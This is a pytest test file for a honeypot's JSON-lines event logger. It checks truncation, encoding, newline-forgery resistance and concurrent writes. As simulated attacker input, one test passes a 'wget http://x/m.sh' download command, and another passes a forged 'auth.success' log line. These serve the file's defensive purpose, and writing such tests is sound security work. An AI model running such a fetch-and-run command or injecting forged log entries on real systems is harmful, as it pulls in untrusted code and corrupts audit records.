"""Tests for honeypot.event_logger.

Run from the repository root:
    python -m pytest
"""

import json
import threading
from datetime import datetime, timezone

import pytest

from honeypot.event_logger import (
    CORE_FIELDS,
    EVENT_COMMAND,
    EVENT_LOGIN_FAILED,
    MAX_FIELD_LENGTH,
    EventLogger,
    new_session_id,
)

BASE = dict(
    protocol="ssh",
    session_id="abc123def456",
    src_ip="203.0.113.7",
    src_port=51122,
    dst_port=22,
)


@pytest.fixture
def log_path(tmp_path):
    return tmp_path / "logs" / "events.jsonl"


@pytest.fixture
def logger(log_path):
    return EventLogger(log_path)


def read_events(path):
    with path.open(encoding="utf-8") as f:
        return [json.loads(line) for line in f]


def test_writes_one_json_line_with_core_fields(logger, log_path):
    logger.log(EVENT_LOGIN_FAILED, **BASE, username="root", password="123456")

    events = read_events(log_path)
    assert len(events) == 1
    event = events[0]
    assert CORE_FIELDS <= event.keys()
    assert event["event_type"] == EVENT_LOGIN_FAILED
    assert event["sensor"] == "maplepot-01"
    assert event["username"] == "root"
    assert event["password"] == "123456"


def test_timestamp_is_utc_iso8601(logger, log_path):
    logger.log(EVENT_COMMAND, **BASE, command="id")

    stamp = datetime.fromisoformat(read_events(log_path)[0]["timestamp"])
    assert stamp.utcoffset() == timezone.utc.utcoffset(None)


def test_creates_missing_log_directory(log_path):
    assert not log_path.parent.exists()
    EventLogger(log_path)
    assert log_path.parent.is_dir()


def test_core_fields_cannot_be_overridden(logger, log_path):
    with pytest.raises(ValueError, match="sensor"):
        logger.log(EVENT_COMMAND, **BASE, sensor="spoofed")
    assert not log_path.exists()


def test_long_attacker_input_is_truncated(logger, log_path):
    logger.log(EVENT_COMMAND, **BASE, command="A" * 50_000)

    command = read_events(log_path)[0]["command"]
    assert command.startswith("A" * MAX_FIELD_LENGTH)
    assert command.endswith("...[truncated]")
    assert len(command) == MAX_FIELD_LENGTH + len("...[truncated]")


def test_invalid_utf8_bytes_do_not_crash(logger, log_path):
    logger.log(EVENT_COMMAND, **BASE, command=b"\xff\xfe wget http://x/m.sh")

    assert read_events(log_path)[0]["command"] == "\ufffd\ufffd wget http://x/m.sh"


def test_non_ascii_is_escaped_and_round_trips(logger, log_path):
    text = "echo пароль 密码"
    logger.log(EVENT_COMMAND, **BASE, command=text)

    raw = log_path.read_bytes()
    assert raw.isascii()
    assert read_events(log_path)[0]["command"] == text


def test_newline_injection_cannot_forge_a_log_line(logger, log_path):
    forged = '{"event_type": "auth.success", "src_ip": "10.0.0.1"}'
    logger.log(EVENT_COMMAND, **BASE, command=f"ls\n{forged}")

    lines = log_path.read_text(encoding="utf-8").splitlines()
    assert len(lines) == 1
    assert read_events(log_path)[0]["command"] == f"ls\n{forged}"


def test_concurrent_writes_produce_valid_lines(logger, log_path):
    threads, per_thread = 8, 200

    def worker():
        for _ in range(per_thread):
            logger.log(EVENT_COMMAND, **BASE, command="uname -a")

    pool = [threading.Thread(target=worker) for _ in range(threads)]
    for t in pool:
        t.start()
    for t in pool:
        t.join()

    events = read_events(log_path)
    assert len(events) == threads * per_thread
    assert all(e["command"] == "uname -a" for e in events)


def test_echo_prints_the_event(log_path, capsys):
    EventLogger(log_path, echo=True).log(EVENT_COMMAND, **BASE, command="whoami")

    printed = json.loads(capsys.readouterr().out)
    assert printed["command"] == "whoami"


def test_session_ids_are_unique_hex():
    ids = {new_session_id() for _ in range(1000)}
    assert len(ids) == 1000
    assert all(len(i) == 12 and int(i, 16) >= 0 for i in ids)
